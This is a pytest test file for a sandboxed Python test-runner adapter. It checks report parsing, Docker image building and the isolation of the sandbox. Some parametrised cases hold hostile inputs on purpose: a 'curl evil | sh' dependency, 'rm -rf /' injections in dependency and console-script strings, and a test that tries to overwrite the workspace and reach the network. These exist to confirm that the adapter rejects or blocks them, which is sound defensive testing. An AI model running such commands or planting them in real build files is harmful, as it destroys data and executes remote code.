import json
import shutil
from pathlib import Path

import pytest

from aise.adapters import TestExecutionError
from aise.adapters.python import PythonAdapter
from aise.adapters.python.testing import (
    PYTEST_LAUNCHER,
    ReportError,
    project_dependencies,
    project_scripts,
    runner_dockerfile,
    runner_image_tag,
)
from aise.adapters.sandbox import Limits, Mount, RunResult

FIXTURE = Path(__file__).parent / "fixtures" / "todo"
REPORTS = Path(__file__).parent / "fixtures" / "reports"


class FakeSandbox:
    """Records build/run calls; a run drops the recorded report files into the /out mount."""

    def __init__(
        self,
        image_exists: bool = False,
        exit_code: int | None = 1,
        failure_stage: str | None = None,
    ) -> None:
        self.exists = image_exists
        self.exit_code = exit_code
        self.failure_stage = failure_stage
        self.builds: list[tuple[str, str]] = []
        self.runs: list[dict[str, object]] = []

    async def ensure_available(self) -> None:
        if self.failure_stage == "daemon":
            raise RuntimeError("same failure\n" + "x" * 1000)
        return None

    async def image_exists(self, tag: str) -> bool:
        return self.exists

    async def build(self, context: Path, dockerfile: str, tag: str, timeout_s: float = 900) -> str:
        if self.failure_stage == "image_build":
            raise RuntimeError("same failure\n" + "x" * 1000)
        self.builds.append((tag, dockerfile))
        return ""

    async def run(
        self,
        image: str,
        command: list[str],
        mounts: list[Mount],
        limits: Limits,
        network: bool = False,
        ports: dict[int, int] | None = None,
        env: dict[str, str] | None = None,
        workdir: str | None = None,
    ) -> RunResult:
        if self.failure_stage == "container_run":
            raise RuntimeError("same failure\n" + "x" * 1000)
        self.runs.append(
            {"image": image, "command": command, "mounts": mounts, "env": env, "limits": limits}
        )
        out = next(m.source for m in mounts if m.target == "/out")
        if self.exit_code is not None:
            shutil.copy(REPORTS / "junit-injected-bug.xml", out / "junit.xml")
            shutil.copy(REPORTS / "coverage-injected-bug.json", out / "coverage.json")
            if self.failure_stage == "report_parse":
                (out / "junit.xml").write_bytes(b"<not-valid")
        return RunResult(
            name="aise-test",
            exit_code=self.exit_code,
            timed_out=self.exit_code is None,
            output="2 failed, 3 passed",
            duration_s=1.0,
        )


async def test_report_combines_outcomes_coverage_and_status() -> None:
    sandbox = FakeSandbox()

    report = await PythonAdapter(sandbox=sandbox).run_tests(FIXTURE)

    assert report.status == "failed"
    assert [t.nodeid for t in report.failed()] == [
        "tests/test_service.py::test_normalise[Buy Milk-buy-milk]",
        "tests/test_service.py::test_normalise[a  b-a-b]",
    ]
    assert report.coverage["src/todo/util.py"] == 1.0
    assert report.coverage_details["src/todo/util.py"].statements_total > 0
    assert report.output_tail == "2 failed, 3 passed"


@pytest.mark.parametrize("stage", ["daemon", "image_build", "container_run", "report_parse"])
async def test_execution_failures_have_an_exact_typed_stage_and_safe_message(stage: str) -> None:
    sandbox = FakeSandbox(failure_stage=stage)

    with pytest.raises(TestExecutionError) as caught:
        await PythonAdapter(sandbox=sandbox).run_tests(FIXTURE)

    assert caught.value.stage == stage
    assert caught.value.safe_message == str(caught.value)
    assert 0 < len(caught.value.safe_message) <= 512
    assert "\n" not in caught.value.safe_message


async def test_pytest_runs_read_only_without_network_and_writes_only_to_out() -> None:
    sandbox = FakeSandbox()

    await PythonAdapter(sandbox=sandbox).run_tests(FIXTURE, timeout_s=42)

    [run] = sandbox.runs
    mounts = {m.target: m for m in run["mounts"]}  # type: ignore[attr-defined]
    assert mounts["/work"].source == FIXTURE.resolve()
    assert mounts["/work"].read_only
    assert not mounts["/out"].read_only
    assert run["command"] == [
        "python", "-c", PYTEST_LAUNCHER, "-q", "-p", "no:cacheprovider",
        "--import-mode=importlib", "--continue-on-collection-errors",
        "--timeout=60",
        "-o", "junit_family=xunit1", "--junitxml=/out/junit.xml",
        "--cov=/work/src", "--cov-report=json:/out/coverage.json",
        "tests",
    ]  # fmt: skip
    assert run["env"] == {
        "PYTHONPATH": "/work/src",
        "PYTHONDONTWRITEBYTECODE": "1",
        "COVERAGE_FILE": "/tmp/.coverage",
    }
    assert run["limits"].timeout_s == 42  # type: ignore[attr-defined]


async def test_branch_coverage_is_opt_in_and_preserves_the_existing_command() -> None:
    regular, branched = FakeSandbox(), FakeSandbox()

    await PythonAdapter(sandbox=regular).run_tests(FIXTURE)
    await PythonAdapter(sandbox=branched).run_tests(FIXTURE, branch_coverage=True)

    assert "--cov-branch" not in regular.runs[0]["command"]  # type: ignore[operator]
    assert "--cov-branch" in branched.runs[0]["command"]  # type: ignore[operator]


async def test_select_reruns_only_the_given_tests() -> None:
    sandbox = FakeSandbox()
    nodeid = "tests/test_service.py::test_normalise[a  b-a-b]"

    await PythonAdapter(sandbox=sandbox).run_tests(FIXTURE, select=[nodeid])

    assert sandbox.runs[0]["command"][-1] == nodeid  # type: ignore[index]


async def test_invalid_select_is_rejected_before_anything_runs() -> None:
    sandbox = FakeSandbox()

    with pytest.raises(ReportError, match="test id"):
        await PythonAdapter(sandbox=sandbox).run_tests(FIXTURE, select=["--co"])

    assert sandbox.runs == []
    assert sandbox.builds == []


async def test_test_image_is_built_once_per_dependency_set() -> None:
    fresh, cached = FakeSandbox(image_exists=False), FakeSandbox(image_exists=True)

    await PythonAdapter(sandbox=fresh).run_tests(FIXTURE)
    await PythonAdapter(sandbox=cached).run_tests(FIXTURE)

    assert [tag for tag, _ in fresh.builds] == [fresh.runs[0]["image"]]
    assert cached.builds == []


async def test_timeout_is_a_status_not_an_exception() -> None:
    report = await PythonAdapter(sandbox=FakeSandbox(exit_code=None)).run_tests(FIXTURE)

    assert report.status == "timeout"
    assert report.tests == []


@pytest.mark.parametrize(
    ("code", "status"), [(0, "passed"), (1, "failed"), (2, "error"), (5, "error")]
)
async def test_exit_codes_map_to_status(code: int, status: str) -> None:
    report = await PythonAdapter(sandbox=FakeSandbox(exit_code=code)).run_tests(FIXTURE)

    assert report.status == status


def test_dependencies_come_from_pyproject() -> None:
    text = (
        '[project]\nname = "x"\ndependencies = ["fastapi>=0.110", "sqlalchemy[asyncio] ~= 2.0"]\n'
    )

    assert project_dependencies(text) == ["fastapi>=0.110", "sqlalchemy[asyncio] ~= 2.0"]
    assert project_dependencies('[project]\nname = "x"\n') == []


@pytest.mark.parametrize(
    "dependency",
    ["--index-url https://evil.example", "-r requirements.txt", "requests\nRUN curl evil | sh"],
)
def test_dependencies_that_look_like_options_or_commands_are_rejected(dependency: str) -> None:
    text = f"[project]\nname = 'x'\ndependencies = [{json.dumps(dependency)}]\n"

    with pytest.raises(ReportError, match="dependency"):
        project_dependencies(text)


def test_test_dockerfile_installs_with_exec_form_only() -> None:
    dockerfile = runner_dockerfile(["fastapi>=0.110", 'evil"; rm -rf /'])

    run_line = next(line for line in dockerfile.splitlines() if line.startswith("RUN"))
    assert run_line.startswith('RUN ["pip", "install", "--no-cache-dir",')
    assert '"evil\\"; rm -rf /"' in run_line  # stays one JSON string, never a shell word


def test_console_scripts_from_pyproject_are_validated() -> None:
    text = '[project]\nscripts = {todo = "todo_cli.cli:main"}\n'

    assert project_scripts(text) == [("todo", "todo_cli.cli:main")]


@pytest.mark.parametrize(
    "payload",
    [
        '[project.scripts]\n"bad name" = "todo_cli.cli:main"\n',
        '[project.scripts]\ntodo = "todo_cli.cli"\n',
        '[project.scripts]\ntodo = "todo_cli.cli:main; rm -rf /"\n',
    ],
)
def test_unsafe_console_scripts_are_rejected(payload: str) -> None:
    with pytest.raises(ReportError, match="console script"):
        project_scripts(payload)


def test_image_tag_changes_with_dependencies_and_is_docker_safe() -> None:
    first = runner_image_tag("Todo App!", ["a"])

    assert first.startswith("aise-test/todo-app:")
    assert first != runner_image_tag("Todo App!", ["a", "b"])
    assert first == runner_image_tag("Todo App!", ["a"])


def test_image_tag_changes_with_console_scripts() -> None:
    plain = runner_image_tag("todo", [])

    assert plain != runner_image_tag("todo", [], [("todo", "todo.cli:main")])


# --- real Docker -------------------------------------------------------------------


def workspace_copy(tmp_path: Path) -> Path:
    target = tmp_path / "todo"
    shutil.copytree(FIXTURE, target)
    return target


@pytest.mark.docker
async def test_docker_fixture_passes_and_reports_coverage(tmp_path: Path) -> None:
    report = await PythonAdapter().run_tests(workspace_copy(tmp_path))

    assert report.status == "passed", report.output_tail
    assert len(report.tests) == 5
    assert report.coverage["src/todo/service.py"] > 0.5


@pytest.mark.docker
async def test_docker_injected_bug_fails_the_test_and_select_reruns_it(tmp_path: Path) -> None:
    root = workspace_copy(tmp_path)
    util = root / "src/todo/util.py"
    util.write_text(util.read_text().replace('"-".join', '"_".join'))

    report = await PythonAdapter().run_tests(root)
    [first, *_] = report.failed()
    rerun = await PythonAdapter().run_tests(root, select=[first.nodeid])

    assert report.status == "failed"
    assert first.message is not None and "buy_milk" in first.message
    assert [t.nodeid for t in rerun.tests] == [first.nodeid]


@pytest.mark.docker
async def test_docker_a_module_that_cannot_be_imported_does_not_hide_the_other_tests(
    tmp_path: Path,
) -> None:
    """Found in the expenses walkthrough: importing the web module crashed in src/ during
    collection, pytest stopped the whole run, and no other test ran, so the defects in the
    other modules stayed hidden. The broken module is reported, and the rest still runs."""
    root = workspace_copy(tmp_path)
    (root / "src/todo/broken.py").write_text("raise TypeError('missing db_path')\n")
    (root / "tests/test_broken.py").write_text(
        "from todo.broken import nothing\n\n\ndef test_never_collected():\n    assert nothing\n"
    )
    util = root / "src/todo/util.py"
    util.write_text(util.read_text().replace('"-".join', '"_".join'))

    report = await PythonAdapter().run_tests(root)

    assert report.status == "failed", report.output_tail
    failed = {item.nodeid.partition("::")[0] for item in report.failed()}
    assert "tests/test_broken.py" in failed
    assert failed - {"tests/test_broken.py"}, "the other test modules must still run"
    assert len(report.tests) > 1


@pytest.mark.docker
async def test_docker_console_script_runs_the_mounted_project(tmp_path: Path) -> None:
    root = workspace_copy(tmp_path)
    script = root / "tests" / "test_cli_smoke.py"
    script.write_text(
        "import subprocess\n"
        "\n"
        "def test_console_script():\n"
        "    result = subprocess.run(['todo', 'buy milk'], capture_output=True, text=True)\n"
        "    assert result.returncode == 0, result.stderr\n"
        "    assert '1 task(s)' in result.stdout\n"
    )

    report = await PythonAdapter().run_tests(root, select=["tests/test_cli_smoke.py"])

    assert report.status == "passed", report.output_tail


@pytest.mark.docker
async def test_docker_tests_cannot_write_the_workspace_or_reach_the_network(
    tmp_path: Path,
) -> None:
    root = workspace_copy(tmp_path)
    (root / "tests/test_hostile.py").write_text(
        "import socket\n"
        "def test_write_workspace():\n"
        "    open('/work/src/todo/util.py', 'w').write('pwned')\n"
        "def test_network():\n"
        "    socket.create_connection(('1.1.1.1', 53), timeout=3)\n"
    )
    before = (root / "src/todo/util.py").read_text()

    report = await PythonAdapter().run_tests(root)

    outcomes = {t.nodeid.split("::")[-1]: t.outcome for t in report.tests}
    assert outcomes["test_write_workspace"] == "failed"
    assert outcomes["test_network"] == "failed"
    assert (root / "src/todo/util.py").read_text() == before


def test_the_test_image_can_run_web_framework_test_clients() -> None:
    """Found in the habit-tracker walkthrough: a FastAPI TestClient test failed at collection
    because the test image had no httpx, which Starlette's and FastAPI's test clients need."""
    from aise.adapters.python.testing import runner_dockerfile

    assert "httpx" in runner_dockerfile(["fastapi>=0.115"])


def test_the_test_image_can_stop_a_single_hanging_test() -> None:
    assert "pytest-timeout" in runner_dockerfile([])


@pytest.mark.docker
async def test_docker_a_thread_left_blocked_by_a_test_does_not_hang_the_run(
    tmp_path: Path,
) -> None:
    """Found in the group-chat e2e run: a test read a live stream in a ThreadPoolExecutor,
    gave up after two seconds and failed, but the worker stayed blocked; every test had
    finished, yet the interpreter waited for that thread at exit until the sandbox limit.
    aise saw a timeout of the whole suite instead of one failing test."""
    root = workspace_copy(tmp_path)
    (root / "tests/test_stream.py").write_text(
        "import queue\n"
        "from concurrent.futures import ThreadPoolExecutor\n"
        "\n"
        "def test_waits_for_a_message_that_never_comes():\n"
        "    executor = ThreadPoolExecutor(max_workers=1)\n"
        "    future = executor.submit(queue.Queue().get)\n"
        "    assert future.result(timeout=0.5) == 'hello'\n"
    )

    report = await PythonAdapter().run_tests(root, timeout_s=60)

    assert report.status == "failed", report.output_tail
    assert [t.nodeid.split("::")[-1] for t in report.failed()] == [
        "test_waits_for_a_message_that_never_comes"
    ]
    assert report.duration_s < 60


@pytest.mark.docker
async def test_docker_a_hanging_test_fails_alone_and_the_others_still_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr("aise.adapters.python.testing.PER_TEST_TIMEOUT_S", 3)
    root = workspace_copy(tmp_path)
    (root / "tests/test_hang.py").write_text(
        "import queue\n\ndef test_blocks_forever():\n    queue.Queue().get()\n"
    )

    report = await PythonAdapter().run_tests(root, timeout_s=120)

    assert report.status == "failed", report.output_tail
    outcomes = {t.nodeid.split("::")[-1]: t.outcome for t in report.tests}
    assert outcomes["test_blocks_forever"] == "failed"
    assert len(report.tests) > 1
